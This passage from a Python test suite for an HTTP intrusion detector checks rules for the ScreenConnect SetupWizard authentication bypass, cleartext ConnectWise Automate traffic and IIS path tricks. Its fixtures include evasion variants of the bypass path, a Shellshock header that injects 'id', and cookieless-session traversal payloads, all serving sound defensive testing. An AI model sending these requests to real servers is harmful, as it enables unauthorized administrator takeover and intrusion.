    check("dedup: a repeated write stage is still rate-limited", not c)
    d = send(PL_FIXTURES["NEG2"][0], "c4", 4.0)
    check("dedup: an unannotated repeat is still rate-limited", not d)
    check("dedup: suppressions counted",
          w.stats["attacks_suppressed"] >= 2)


# ---------------------------------------------------------------------------
# Preflight W: ConnectWise tier (CW1 HTTP-129, CW2 HTTP-130, CW-A1, CW-A2)
# ---------------------------------------------------------------------------
CW1_POSITIVES = {
    "poc": b"/SetupWizard.aspx/",
    "huntress": b"/SetupWizard.aspx/literallyanything",
    "case": b"/setupwizard.ASPX/x",
    "pct_slash": b"/SetupWizard.aspx%2Fx",
    "pct_backslash": b"/SetupWizard.aspx%5Cx",
    "iis_unicode": b"/SetupWizard.aspx%u002Fx",
    "dot_segment": b"/x/../SetupWizard.aspx/a",
    "double_slash": b"//SetupWizard.aspx//",
    "trailing_dot": b"/SetupWizard.aspx./x",
    "virtual_dir": b"/sc/SetupWizard.aspx/a",
    "absolute_form": b"http://sc.lab:8040/SetupWizard.aspx/a",
}
# Which of those differ from the path as it arrived. Case folding alone is
# not an evasion: it is how the server compares.
CW1_EVASION = {"pct_slash", "pct_backslash", "iis_unicode", "dot_segment",
               "double_slash", "trailing_dot"}
CW1_NEGATIVES = {
    "exact": b"/SetupWizard.aspx",
    "query_only": b"/SetupWizard.aspx?x=/y",
    "longer_name": b"/SetupWizard.aspxx/a",
    "split_name": b"/Setup/Wizard.aspx/a",
    "other_ext": b"/SetupWizard.aspx.bak/a",
    "other_page": b"/Login.aspx/a",
}
CW2_POSITIVES = {
    "agent": (b"/LabTech/Agent.aspx", "agent"),
    "deployment": (b"/labtech/Deployment.aspx?InstallerToken=PLACEHOLDER",
                   "deployment"),
    "subpath": (b"/automate/LabTech/Agent.aspx", "agent"),
    "bare": (b"/LabTech/", "unclassified"),
    "unknown_endpoint": (b"/LabTech/Something.aspx", "unclassified"),
}
CW2_NEGATIVES = {
    "longer_segment": b"/LabTechnician/x",
    "suffixed": b"/foo/LabTechX/Agent.aspx",
    "query": b"/x?LabTech=1",
}


def _cw_req(target, method=b"GET", extra=b"", body=b""):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: cw.lab\r\n" + extra
    return h + b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body


def _cw_fire(raw, port=8040, src="198.51.100.7", dst="203.0.113.9",
             now=1.0, from_client=True, flow="cw", watch=None):
    w = watch or hw.HttpWatch()
    return [f for f in w.feed(flow, src, dst, port, raw, from_client, now=now)
            if f.code in ("HTTP-129", "HTTP-130")]


def _cw_h2(target, method=b"POST", peer=("198.51.100.7", "203.0.113.9", 8040),
           armory=None, dedup=None):
    st = hw.H2ConnectionState("cwh2", synced=True, peer=peer,
                              connectwise_armory=armory, automate_dedup=dedup)
    blk = b"".join(_hpack_literal(n, v) for n, v in [
        (b":method", method), (b":path", target), (b":scheme", b"http"),
        (b":authority", b"cw.lab")])
    return [f for f in st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                           hw.FLAG_END_HEADERS, 1, blk)],
                               from_client=True, now=1.0)
            if f.code in ("HTTP-129", "HTTP-130")]


def test_cw1_positives():
    for name, target in CW1_POSITIVES.items():
        got = _cw_fire(_cw_req(target))
        check(f"CW1 {name}: HTTP-129 fires",
              [f.code for f in got] == ["HTTP-129"])
        if not got:
            continue
        f = got[0]
        check(f"CW1 {name}: High on GET", f.severity == hw.HIGH)
        check(f"CW1 {name}: exact confidence", f.confidence == hw.EXACT)
        check(f"CW1 {name}: carries CVE-2024-1709",
              tuple(f.cves) == ("CVE-2024-1709",))
        check(f"CW1 {name}: raw and normalized path both recorded",
              f.evidence["raw_path"] == target.decode()
              and f.evidence["normalized_path"].startswith("/"))
        check(f"CW1 {name}: encoding_evasion is "
              f"{name in CW1_EVASION}",
              f.evidence.get("encoding_evasion", False)
              == (name in CW1_EVASION))
        check(f"CW1 {name}: default-port annotation",
              f.evidence.get("sc_default_port") is True)


def test_cw1_negatives():
    for name, target in CW1_NEGATIVES.items():
        check(f"CW1 {name}: must not fire", not _cw_fire(_cw_req(target)))
    # the pattern in a header or a body is never a carrier
    hdr = _cw_req(b"/", extra=b"Referer: http://x/SetupWizard.aspx/a\r\n"
                             b"Cookie: p=/SetupWizard.aspx/a\r\n")
    check("CW1: Referer and Cookie are not carriers", not _cw_fire(hdr))
    body = _cw_req(b"/post", b"POST",
                   b"Content-Type: application/x-www-form-urlencoded\r\n",
                   b"u=/SetupWizard.aspx/a")
    check("CW1: the body is not a carrier", not _cw_fire(body))
    # a doubly-encoded escape stays literal: decoding runs once
    check("CW1: no second percent-decode",
          not _cw_fire(_cw_req(b"/SetupWizard.aspx%252Fx")))


def test_cw1_severity_and_postback():
    enc = b"Content-Type: application/x-www-form-urlencoded\r\n"
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/", b"POST", enc,
                           b"__VIEWSTATE=PLACEHOLDER&x=1"))
    check("CW1 POST: Critical", got and got[0].severity == hw.CRITICAL)
    check("CW1 POST: wizard_postback annotation",
          got and got[0].evidence.get("wizard_postback") is True)
    check("CW1 POST: the body is never logged",
          got and not any("VIEWSTATE" in str(v)
                          for k, v in got[0].evidence.items()
                          if k != "wizard_postback"))
    # a POST with no __VIEWSTATE is still Critical; the annotation is absent
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/", b"POST", enc, b"x=1"))
    check("CW1 POST without __VIEWSTATE: still Critical, no annotation",
          got and got[0].severity == hw.CRITICAL
          and "wizard_postback" not in got[0].evidence)
    # __VIEWSTATE under another content type does not earn the annotation
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/", b"POST",
                           b"Content-Type: text/plain\r\n",
                           b"__VIEWSTATE=x"))
    check("CW1 POST: annotation needs the urlencoded type",
          got and "wizard_postback" not in got[0].evidence)
    for method in (b"HEAD", b"PUT", b"OPTIONS"):
        got = _cw_fire(_cw_req(b"/SetupWizard.aspx/", method))
        check(f"CW1 {method.decode()}: High, not Critical",
              got and got[0].severity == hw.HIGH)
    # a non-default port still fires; only the annotation goes away
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/"), port=443)
    check("CW1: fires off the default port, without the annotation",
          got and "sc_default_port" not in got[0].evidence)


def test_cw2_fires_and_classifies():
    for name, (target, klass) in CW2_POSITIVES.items():
        got = _cw_fire(_cw_req(target), port=80)
        check(f"CW2 {name}: HTTP-130 fires",
              [f.code for f in got] == ["HTTP-130"])
        if not got:
            continue
        f = got[0]
        check(f"CW2 {name}: endpoint class {klass}",
              f.evidence["endpoint_class"] == klass)
        check(f"CW2 {name}: High", f.severity == hw.HIGH)
        check(f"CW2 {name}: posture confidence",
              f.confidence == hw.POSTURE)
        check(f"CW2 {name}: carries CVE-2025-11492",
              tuple(f.cves) == ("CVE-2025-11492",))
        check(f"CW2 {name}: request_count starts at 1",
              f.evidence["request_count"] == 1)
        check(f"CW2 {name}: default_port annotation",
              f.evidence.get("default_port") is True)
    for name, target in CW2_NEGATIVES.items():
        check(f"CW2 {name}: must not fire",
              not _cw_fire(_cw_req(target), port=80))
    # the class never gates: an unknown endpoint is still a finding
    got = _cw_fire(_cw_req(b"/LabTech/Totally-New.aspx"), port=80)
    check("CW2: an unverified endpoint is labelled, not dropped",
          got and got[0].evidence["endpoint_class"] == "unclassified")


def test_cw2_dedup():
    w = hw.HttpWatch()
    seen = 0
    for i in range(6):
        seen += len(_cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80,
                             src="10.1.0.5", dst="10.1.0.9",
                             now=100.0 + i * 60, flow=f"d{i}", watch=w))
    check("CW2 dedup: one finding per pair per 24 h", seen == 1)
    check("CW2 dedup: the rest are counted as suppressed",
          w.stats["automate_cleartext_suppressed"] == 5)
    got = _cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80, src="10.1.0.5",
                   dst="10.1.0.9", now=100.0 + 86401.0, flow="later", watch=w)
    check("CW2 dedup: the next window carries an exact request count",
          got and got[0].evidence["request_count"] == 6)
    check("CW2 dedup: window is 24 h",
          got and got[0].evidence["dedup_window_seconds"] == 86400.0)
    # a different client is a different key
    other = _cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80,
                     src="10.1.0.6", dst="10.1.0.9", now=200.0,
                     flow="other", watch=w)
    check("CW2 dedup: keyed per client/server pair", len(other) == 1)


def test_cw_a1_code_fetch():
    def exchange(body, target=b"/LabTech/Deployment.aspx", ctype=b"application/octet-stream"):
        w = hw.HttpWatch()
        w.feed("g", "10.2.0.5", "10.2.0.9", 80, _cw_req(target), True, now=10.0)
        resp = (b"HTTP/1.1 200 OK\r\nContent-Type: " + ctype
                + b"\r\nContent-Length: " + str(len(body)).encode()
                + b"\r\n\r\n" + body)
        return [f for f in w.feed("g", "10.2.0.5", "10.2.0.9", 80, resp,
                                  False, now=11.0) if f.code == "HTTP-130"]
    got = exchange(b"MZ\x90\x00\x03LABCWSECRET")
    check("CW-A1: PE magic annotates a code fetch",
          got and got[0].evidence.get("cleartext_code_fetch") is True)
    check("CW-A1: carrier recorded as pe",
          got and got[0].evidence.get("code_carrier") == "pe")
    check("CW-A1: paired response status recorded",
          got and got[0].evidence.get("response_status") == 200)
    check("CW-A1: the body is never logged",
          got and "LABCWSECRET" not in str(got[0].evidence))
    got = exchange(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1")
    check("CW-A1: MSI/OLE magic annotates a code fetch",
          got and got[0].evidence.get("code_carrier") == "msi_ole")
    # a Deployment.aspx answer is an installer response even without magic
    got = exchange(b"<html>redirecting</html>", ctype=b"text/html")
    check("CW-A1: a Deployment.aspx response counts as an installer leg",
          got and got[0].evidence.get("code_carrier")
          == "deployment_response")
    # an Agent.aspx check-in answer is not a code fetch
    got = exchange(b"OK", target=b"/LabTech/Agent.aspx", ctype=b"text/plain")
    check("CW-A1: an ordinary agent answer is not a code fetch", not got)
    # a bare version string is recorded as-is and compared against nothing
    got = exchange(b"250.123", target=b"/LabTech/Agent.aspx",
                   ctype=b"text/plain")
    check("CW-A1: a plain Agent.aspx version body is still not a code fetch",
          not got)
    # The magic must be AT THE START, not merely present in the first
    # bytes. An agent answer that happens to contain the two letters is not
    # a PE, and a substring search would make every such page a code fetch.
    got = exchange(b"OK MZ ok", target=b"/LabTech/Agent.aspx",
                   ctype=b"text/plain")
    check("CW-A1: MZ inside the body, not at its start, is not a code fetch",
          not got)
    got = exchange(b"x\xd0\xcf\x11\xe0yz", target=b"/LabTech/Agent.aspx",
                   ctype=b"text/plain")
    check("CW-A1: OLE magic one byte in is not a code fetch", not got)
    # and at the start it still is
    got = exchange(b"MZ ok", target=b"/LabTech/Agent.aspx",
                   ctype=b"text/plain")
    check("CW-A1: the same bytes at offset 0 are a code fetch",
          got and got[0].evidence.get("code_carrier") == "pe")
    # a code-bearing response on a non-Automate path is not ours
    w = hw.HttpWatch()
    w.feed("h", "10.2.0.5", "10.2.0.9", 80, _cw_req(b"/download/x.exe"),
           True, now=10.0)
    body = b"MZ\x90\x00"
    resp = (b"HTTP/1.1 200 OK\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body)
    check("CW-A1: a PE on a non-/LabTech/ path fires nothing",
          not [f for f in w.feed("h", "10.2.0.5", "10.2.0.9", 80, resp,
                                 False, now=11.0) if f.code == "HTTP-130"])


def test_cw_a1_own_dedup_slot():
    """A code fetch must not be swallowed by the routine check-in's slot."""
    w = hw.HttpWatch()
    first = _cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80, src="10.3.0.5",
                     dst="10.3.0.9", now=10.0, flow="k1", watch=w)
    check("CW-A1 slot: the routine check-in fires first", len(first) == 1)
    w.feed("k2", "10.3.0.5", "10.3.0.9", 80,
           _cw_req(b"/LabTech/Deployment.aspx"), True, now=20.0)
    body = b"MZ\x90\x00"
    resp = (b"HTTP/1.1 200 OK\r\nContent-Length: "
            + str(len(body)).encode() + b"\r\n\r\n" + body)
    got = [f for f in w.feed("k2", "10.3.0.5", "10.3.0.9", 80, resp, False,
                             now=21.0) if f.code == "HTTP-130"]
    check("CW-A1 slot: the code fetch still surfaces in the same window",
          len(got) == 1 and got[0].evidence.get("cleartext_code_fetch"))
    # and a second code fetch in the same window IS rate-limited
    w.feed("k3", "10.3.0.5", "10.3.0.9", 80,
           _cw_req(b"/LabTech/Deployment.aspx"), True, now=30.0)
    again = [f for f in w.feed("k3", "10.3.0.5", "10.3.0.9", 80, resp, False,
                               now=31.0) if f.code == "HTTP-130"]
    check("CW-A1 slot: a repeated code fetch is rate-limited", not again)


def test_cw_a2_cross_product():
    w = hw.HttpWatch()
    _cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80, src="10.4.0.5",
             dst="10.4.0.9", now=100.0, flow="a", watch=w)
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/"), port=8040, src="10.4.0.6",
                   dst="10.4.0.9", now=200.0, flow="b", watch=w)
    check("CW-A2: CW1 says the box also serves Automate",
          got and got[0].evidence.get("same_host_automate") is True)
    got = _cw_fire(_cw_req(b"/LabTech/Agent.aspx"), port=80, src="10.4.0.7",
                   dst="10.4.0.9", now=300.0, flow="c", watch=w)
    check("CW-A2: and CW2 says the reverse",
          got and got[0].evidence.get("same_host_screenconnect") is True)
    # a different server gets no annotation
    got = _cw_fire(_cw_req(b"/SetupWizard.aspx/"), port=8040, src="10.4.0.6",
                   dst="10.4.0.99", now=400.0, flow="d", watch=w)
    check("CW-A2: another server carries no link",
          got and "same_host_automate" not in got[0].evidence)
    # never gates: an empty armory still yields the finding
    plain = _cw_fire(_cw_req(b"/SetupWizard.aspx/"), port=8040, now=500.0)
    check("CW-A2: an empty table removes context, never a finding",
          len(plain) == 1 and "same_host_automate" not in plain[0].evidence)


def test_cw_armory_state():
    a = hw.ConnectWiseArmory(ttl=100.0, cap=3)
    a.mark_automate("10.5.0.1", 10.0)
    check("armory: seen inside the TTL", a.automate_seen("10.5.0.1", 90.0))
    check("armory: expired past the TTL",
          not a.automate_seen("10.5.0.1", 200.0))
    check("armory: TTL default is 7 days",
          hw.ConnectWiseArmory().ttl == 7 * 86400.0)
    check("armory: cap default is 4096",
          hw.ConnectWiseArmory().cap == 4096)
    for i in range(4):
        a.mark_automate(f"10.5.1.{i}", 10.0)
    check("armory: capped, oldest evicted", len(a.servers) == 3)
    check("armory: the newest survived", a.automate_seen("10.5.1.3", 20.0))
    # RFC 5952: one entry for one IPv6 server, however it is written
    b = hw.ConnectWiseArmory()
    b.mark_automate("2001:0DB8:0000:0000:0000:0000:0000:0009", 5.0)
    check("armory: non-canonical IPv6 maps to the same entry",
          b.automate_seen("2001:db8::9", 6.0) and len(b.servers) == 1)
    b.mark_screenconnect("2001:db8:0:0::9", 7.0)
    check("armory: still one entry after the second product",
          len(b.servers) == 1
          and b.screenconnect_seen("2001:0db8::0009", 8.0))
    # the two marks are independent
    c = hw.ConnectWiseArmory()
    c.mark_automate("10.5.2.1", 1.0)
    check("armory: automate does not imply screenconnect",
          not c.screenconnect_seen("10.5.2.1", 2.0))
    # a hostname key still works, folded to lower case
    d = hw.ConnectWiseArmory()
    d.mark_automate("Automate.Lab", 1.0)
    check("armory: a non-address key folds case",
          d.automate_seen("automate.lab", 2.0))


def test_cw_h2c():
    for name, target in CW1_POSITIVES.items():
        if name == "absolute_form":
            continue      # h2 :path is origin-form
        got = _cw_h2(target)
        check(f"CW1 {name} over h2c: fires Critical on POST",
              [f.code for f in got] == ["HTTP-129"]
              and got[0].severity == hw.CRITICAL)
    for name, target in CW1_NEGATIVES.items():
        check(f"CW1 {name} over h2c: must not fire", not _cw_h2(target))
    check("CW1 over h2c: wizard_postback is absent (DATA reaches no body)",
          "wizard_postback" not in _cw_h2(b"/SetupWizard.aspx/")[0].evidence)
    for name, (target, klass) in CW2_POSITIVES.items():
        got = _cw_h2(target, peer=("198.51.100.7", "203.0.113.9", 80))
        check(f"CW2 {name} over h2c: fires",
              [f.code for f in got] == ["HTTP-130"]
              and got[0].evidence["endpoint_class"] == klass)
    for name, target in CW2_NEGATIVES.items():
        check(f"CW2 {name} over h2c: must not fire",
              not _cw_h2(target, peer=("198.51.100.7", "203.0.113.9", 80)))
    # the dedup works on h2c too, which is why peer is plumbed into the
    # h2 connection state at all
    armory, dedup = hw.ConnectWiseArmory(), hw.LeakDedup(86400.0)
    peer = ("10.6.0.5", "10.6.0.9", 80)
    first = _cw_h2(b"/LabTech/Agent.aspx", peer=peer, armory=armory,
                   dedup=dedup)
    second = _cw_h2(b"/LabTech/Agent.aspx", peer=peer, armory=armory,
                    dedup=dedup)
    check("CW2 over h2c: deduped per pair", len(first) == 1 and not second)
    check("CW2 over h2c: feeds the armory for CW-A2",
          armory.automate_seen("10.6.0.9", 1.0))
    # and with no peer at all (a synthetic call site) nothing crashes
    check("CW tier: no peer means no dedup and no annotations",
          len(_cw_h2(b"/LabTech/Agent.aspx", peer=None)) == 1)


def test_cw_registry_and_catalog():
    r129 = hw.FINDING_REGISTRY["HTTP-129"]
    r130 = hw.FINDING_REGISTRY["HTTP-130"]
    check("CW1 registry: name, tier, severity, confidence",
          r129.name == "screenconnect_setupwizard_pathinfo"
          and r129.tier == "E" and r129.severity == hw.HIGH
          and r129.confidence == hw.EXACT)
    check("CW2 registry: name, tier, severity, confidence",
          r130.name == "automate_agent_cleartext"
          and r130.tier == "C" and r130.severity == hw.HIGH
          and r130.confidence == hw.POSTURE)
    check("CW1 is attack-class, CW2 is not",
          "HTTP-129" in hw.ATTACK_CODES and "HTTP-130" not in hw.ATTACK_CODES)
    check("CW2 is not in the per-server posture dedup either",
          "HTTP-130" not in hw.POSTURE_DEDUP_CODES)
    c = hw.CVE_CATALOG["CVE-2024-1709"]
    check("CVE-2024-1709: 10.0 and the CNA vector",
          c["score"] == 10.0
          and c["vector"] == "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H")
    check("CVE-2024-1709: KEV with the catalog's own dates",
          c["kev"] and c["kev_added"] == "2024-02-22"
          and c["kev_due"] == "2024-02-29" and c["kev_ransomware"])
    check("CVE-2024-1709: CWE-288", c["cwe"] == "CWE-288")
    m = hw.CVE_CATALOG["CVE-2025-11492"]
    check("CVE-2025-11492: the CNA's 9.6 AV:A, not NVD's 7.5",
          m["score"] == 9.6 and "AV:A" in m["vector"] and not m["kev"])
    check("CVE-2025-11492: CWE-319", m["cwe"] == "CWE-319")
    n = hw.CVE_CATALOG["CVE-2025-11493"]
    check("CVE-2025-11493: 8.8, CWE-494, not KEV",
          n["score"] == 8.8 and n["cwe"] == "CWE-494" and not n["kev"])
    check("CVE-2025-11493 has no finding code of its own",
          not any("CVE-2025-11493" in d.cves
                  for d in hw.FINDING_REGISTRY.values()))
    for cve in ("CVE-2024-1708", "CVE-2025-3935", "CVE-2026-3564",
                "CVE-2026-84869", "CVE-2026-9089", "CVE-2026-6066",
                "CVE-2026-0695", "CVE-2026-0696", "CVE-2025-7204",
                "CVE-2025-11493"):
        check(f"{cve} is in the deferred register with a reason",
              cve in hw.DEFERRED_CVES and len(hw.DEFERRED_CVES[cve]) > 40)


def test_cw_normalizer_units():
    N = hw.cw_normalize_path
    check("normalizer: None and empty give nothing",
          N(None) is None and N(b"") is None and N(b"   ") is None)
    check("normalizer: a bare slash survives", N(b"/")["path"] == b"/")
    check("normalizer: segments are case-folded",
          N(b"/A/B")["segments"] == [b"a", b"b"])
    check("normalizer: repeated slashes collapse",
          N(b"/a///b")["path"] == b"/a/b")
    check("normalizer: dot segments resolve",
          N(b"/a/./b/../c")["path"] == b"/a/c")
    check("normalizer: '..' past the root cannot escape",
          N(b"/../../etc")["path"] == b"/etc")
    check("normalizer: trailing dots and spaces are stripped per segment",
          N(b"/a. /b")["segments"] == [b"a", b"b"])
    check("normalizer: an interior dot is kept",
          N(b"/a.bak/b")["segments"] == [b"a.bak", b"b"])
    check("normalizer: backslash separates",
          N(b"/a\\b")["path"] == b"/a/b")
    check("normalizer: a decoded %5C separates too",
          N(b"/a%5Cb")["path"] == b"/a/b")
    check("normalizer: %uXXXX is resolved",
          N(b"/a%u002Fb")["path"] == b"/a/b")
    check("normalizer: a non-ASCII %u round-trips as UTF-8",
          N(b"/a%u00e9")["segments"] == ["/a\u00e9".encode("utf-8")[1:]])
    check("normalizer: a lone surrogate is left literal",
          b"%ud800" in N(b"/a%ud800")["path"].lower())
    check("normalizer: the query is dropped",
          N(b"/a?b=/c")["path"] == b"/a")
    check("normalizer: the fragment is dropped",
          N(b"/a#/c")["path"] == b"/a")
    check("normalizer: absolute-form keeps only the path",
          N(b"http://h:8040/a/b")["path"] == b"/a/b")
    check("normalizer: an absolute-form target with no path",
          N(b"http://h:8040")["path"] == b"/")
    check("normalizer: a leading // is a path, not an authority",
          N(b"//a/b")["segments"] == [b"a", b"b"])
    check("normalizer: trailing slash recorded",
          N(b"/a/")["trailing_slash"] and not N(b"/a")["trailing_slash"])
    check("unicode decode: left alone without %u",
          hw.cw_unicode_decode(b"/a/b") == b"/a/b")
    M = hw.cw_setupwizard_match
    check("match: the segment alone is not enough",
          not M(N(b"/setupwizard.aspx")))
    check("match: a trailing slash is enough", M(N(b"/setupwizard.aspx/")))
    A = hw.cw_automate_match
    check("automate: depth is recorded",
          A(N(b"/a/b/labtech/agent.aspx"))["depth"] == 2)
    check("automate: the verified endpoint set is exactly two",
          set(hw.AUTOMATE_ENDPOINTS) == {b"agent.aspx", b"deployment.aspx"})
    check("automate: no match without the segment",
          A(N(b"/a/b")) is None)


def test_cw1_critical_survives_dedup():
    """The real chain from one client: the GET opens the wizard, the POST
    creates the administrator. Found in the sealed lab - a shared attack
    dedup slot let the High GET swallow the Critical POST, so the operator
    saw the attempt and not the step that landed."""
    enc = b"Content-Type: application/x-www-form-urlencoded\r\n"
    w = hw.HttpWatch()
    src, dst = "198.51.100.44", "203.0.113.44"

    def send(target, method, body, fid, now):
        return [f for f in w.feed(fid, src, dst, 8040,
                                 _cw_req(target, method,
                                         enc if body else b"", body),
                                 True, now=now) if f.code == "HTTP-129"]
    first = send(b"/SetupWizard.aspx/", b"GET", b"", "g1", 1.0)
    check("CW1 dedup: the High GET fires",
          len(first) == 1 and first[0].severity == hw.HIGH)
    second = send(b"/SetupWizard.aspx/", b"POST", b"__VIEWSTATE=x", "p1", 2.0)
    check("CW1 dedup: the Critical POST still surfaces",
          len(second) == 1 and second[0].severity == hw.CRITICAL)
    check("CW1 dedup: and carries its postback annotation",
          second and second[0].evidence.get("wizard_postback") is True)
    check("CW1 dedup: a repeated GET is rate-limited",
          not send(b"/SetupWizard.aspx/x", b"GET", b"", "g2", 3.0))
    check("CW1 dedup: a repeated POST is rate-limited too",
          not send(b"/SetupWizard.aspx/y", b"POST", b"__VIEWSTATE=x",
                   "p2", 4.0))
    check("CW1 dedup: suppressions counted",
          w.stats["attacks_suppressed"] >= 2)
    # the split is scoped to HTTP-129: another attack code is unaffected
    w2 = hw.HttpWatch()
    sh = (b"GET / HTTP/1.1\r\nHost: v\r\n"
          b"User-Agent: () { :;}; id\r\n\r\n")
    one = [f for f in w2.feed("s1", src, dst, 80, sh, True, now=1.0)
           if f.code == "HTTP-080"]
    two = [f for f in w2.feed("s2", src, dst, 80, sh, True, now=2.0)
           if f.code == "HTTP-080"]
    check("CW1 dedup: the severity split touches no other code",
          len(one) == 1 and not two)


def test_cw_request_only_guard():
    """Both rules judge REQUESTS, and say so rather than relying on a
    response happening to carry no target.

    In ordinary parses a response has target None, so the guard looks
    redundant - which is exactly why it needs a test of its own: the bite
    tier removed it and nothing failed. A response-kind message that does
    carry a target (a misparse, or any future call site that reuses the
    object) must still fire nothing, because a server's own bytes are not
    agent traffic and not an attack on it.
    """
    for target, fn, port in (
            (b"/LabTech/Agent.aspx", hw.check_automate_cleartext, 80),
            (b"/SetupWizard.aspx/", hw.check_screenconnect_wizard, 8040)):
        msg = hw.ParsedMessage(kind="response")
        msg.status = 200
        msg.target = target
        check(f"{fn.__name__}: a response carrying a target fires nothing",
              not fn(msg, peer=("198.51.100.1", "203.0.113.1", port)))
        req = hw.ParsedMessage(kind="request")
        req.method = b"GET"
        req.target = target
        check(f"{fn.__name__}: the same target as a request does fire",
              len(fn(req, peer=("198.51.100.1", "203.0.113.1", port))) == 1)
    # CW-A1 is the mirror image: it judges a RESPONSE, and a request-kind
    # message carrying code must not be read as a server's answer.
    body = b"MZ\x90\x00"
    raw = (b"POST /LabTech/Deployment.aspx HTTP/1.1\r\nHost: x\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    req = hw.ParsedMessage(kind="request")
    req.method = b"POST"
    req.target = b"/LabTech/Deployment.aspx"
    req.body_offset = raw.index(b"\r\n\r\n") + 4
    check("CW-A1: an uploaded PE in a request is not a code fetch",
          hw.automate_code_response(req, raw,
                                    b"/LabTech/Deployment.aspx") is None)


def test_cw_server_version():
    """server_version is a per-SERVER fact, which is why it is recordable.

    HTTP-130 fires on a request and a later response cannot amend it, so a
    version a server states about itself is kept in the armory and carried
    on that server's next finding. A status could not be handled this way -
    it belongs to one request - which is why HTTP-129's response_status is
    a documented gap and this is not.
    """
    def version_exchange(body, target=b"/LabTech/Agent.aspx", watch=None,
                         now=10.0):
        w = watch or hw.HttpWatch()
        w.feed("v", "10.9.0.5", "10.9.0.9", 80, _cw_req(target), True, now=now)
        resp = (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                b"Content-Length: " + str(len(body)).encode()
                + b"\r\n\r\n" + body)
        w.feed("v", "10.9.0.5", "10.9.0.9", 80, resp, False, now=now + 1)
        return w
    w = version_exchange(b"250.123")
    got = [f for f in w.feed("v2", "10.9.0.6", "10.9.0.9", 80,
                             _cw_req(b"/LabTech/Agent.aspx"), True, now=20.0)
           if f.code == "HTTP-130"]
    check("server_version: carried on the server's next finding",
          got and got[0].evidence.get("server_version") == "250.123")
    check("server_version: recorded verbatim, not parsed or compared",
          got and isinstance(got[0].evidence.get("server_version"), str))
    # another server is unaffected
    got = [f for f in w.feed("v3", "10.9.0.6", "10.9.0.99", 80,
                             _cw_req(b"/LabTech/Agent.aspx"), True, now=21.0)
           if f.code == "HTTP-130"]
    check("server_version: scoped to the server that stated it",
          got and "server_version" not in got[0].evidence)
    # a body that is not a bare version is not recorded
    w = version_exchange(b"OK then")
    got = [f for f in w.feed("v4", "10.9.0.6", "10.9.0.9", 80,
                             _cw_req(b"/LabTech/Agent.aspx"), True, now=20.0)
           if f.code == "HTTP-130"]
    check("server_version: a prose body is not a version",
          got and "server_version" not in got[0].evidence)
    # only the agent endpoint states a version
    w = version_exchange(b"250.123", target=b"/LabTech/Deployment.aspx")
    got = [f for f in w.feed("v5", "10.9.0.6", "10.9.0.9", 80,
                             _cw_req(b"/LabTech/Agent.aspx"), True, now=20.0)
           if f.code == "HTTP-130"]
    check("server_version: only an Agent.aspx response is read for it",
          got and "server_version" not in got[0].evidence)
    V = hw.automate_server_version

    def msg_with(body):
        raw = (b"HTTP/1.1 200 OK\r\nContent-Length: "
               + str(len(body)).encode() + b"\r\n\r\n" + body)
        m = hw.ParsedMessage(kind="response")
        m.status = 200
        m.body_offset = raw.index(b"\r\n\r\n") + 4
        return m, raw
    for body, want in ((b"250.123", "250.123"), (b"  250.123  ", "250.123"),
                       (b"25.1.2.3", "25.1.2.3"), (b"250", None),
                       (b"250.123 ok", None), (b"v250.123", None),
                       (b"", None), (b"MZ\x90", None)):
        m, raw = msg_with(body)
        check(f"automate_server_version({body!r}) == {want!r}",
              V(m, raw) == want)
    # the armory expires a version with its TTL
    a = hw.ConnectWiseArmory(ttl=100.0)
    a.mark_version("10.9.1.1", "250.9", 10.0)
    check("server_version: inside the TTL", a.version_for("10.9.1.1", 50.0)
          == "250.9")
    check("server_version: expired past the TTL",
          a.version_for("10.9.1.1", 500.0) is None)
    check("server_version: absent for an unknown server",
          a.version_for("10.9.1.2", 11.0) is None)
    check("server_version: a version does not imply Automate was seen",
          not hw.ConnectWiseArmory().automate_seen("10.9.1.9", 1.0))


# ---------------------------------------------------------------------------
# Preflight Y: IIS / HTTP.sys additions (HTTP-023 NemesIIS, HTTP-024 IIS2Bleed)
# ---------------------------------------------------------------------------
_Y_TOK = "/(S(aaaaaaaaaaaaaaaaaaaaaaaa))"
Y1_POSITIVES = {
    # name: (target, severity, has breakout)
    "POS1": (_Y_TOK + "/x/.../%E2%80%A8placeholder", "critical", True),
    "POS2": (_Y_TOK + "/x/.../%EF%BC%82placeholder", "critical", True),
    "POS3": (_Y_TOK + "/x?p=.../%E2%80%A8placeholder", "critical", True),
    "POS4": (_Y_TOK + "/x/.../placeholder.aspx", "high", False),
}
Y1_NEGATIVES = {
    "NEG1": "/search?q=%E2%80%9Chello%E2%80%9D",
    "NEG2": "/x/.../%E2%80%A8placeholder",
    "NEG3": _Y_TOK + "/default.aspx%E2%80%A8",
    "NEG4": _Y_TOK + "/default.aspx",
    "NEG5": "/(s(aaaa))/x/.../%E2%80%A8p",
    "NEG6": "/(S(aaaa))/x/%EF%BC%8E%EF%BC%8E%EF%BC%8E/p",
    "NEG7": "/(S(aaaa))/x/../y",
}


def _y1_msg(target):
    m = hw.ParsedMessage(kind="request")
    m.method = b"GET"
    m.target = target.encode() if isinstance(target, str) else target
    return m


def _y1_fire(target, peer=("198.51.100.3", "203.0.113.7", 80)):
    return hw.check_nemesiis(_y1_msg(target), peer=peer)


def _y1_h2(target, peer=("198.51.100.3", "203.0.113.7", 80)):
    st = hw.H2ConnectionState("y1h2", synced=True, peer=peer)
    blk = b"".join(_hpack_literal(n, v) for n, v in [
        (b":method", b"GET"), (b":path", target.encode()),
        (b":scheme", b"http"), (b":authority", b"iis.lab")])
